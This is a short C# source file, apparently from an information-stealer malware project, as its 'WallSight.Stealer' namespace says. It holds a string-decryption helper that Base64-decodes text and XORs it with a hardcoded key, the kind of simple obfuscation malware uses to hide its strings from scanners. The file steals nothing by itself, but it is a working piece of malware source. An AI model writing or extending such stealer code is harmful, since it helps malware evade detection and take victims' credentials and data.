using System.Text;

namespace WallSight.Stealer.Utils;

public static class StringCipher
{
    private const string Key = "vBg6r58y";

    public static string Decrypt(string cipherText)
    {
        if (string.IsNullOrEmpty(cipherText))
            return cipherText;

        byte[] encryptedBytes = Convert.FromBase64String(cipherText);
        byte[] keyBytes = Encoding.UTF8.GetBytes(Key);

        byte[] decryptedBytes = new byte[encryptedBytes.Length];
        for (int i = 0; i < encryptedBytes.Length; i++)
        {
            decryptedBytes[i] = (byte)(encryptedBytes[i] ^ keyBytes[i % keyBytes.Length]);
        }

        return Encoding.UTF8.GetString(decryptedBytes);
    }
}
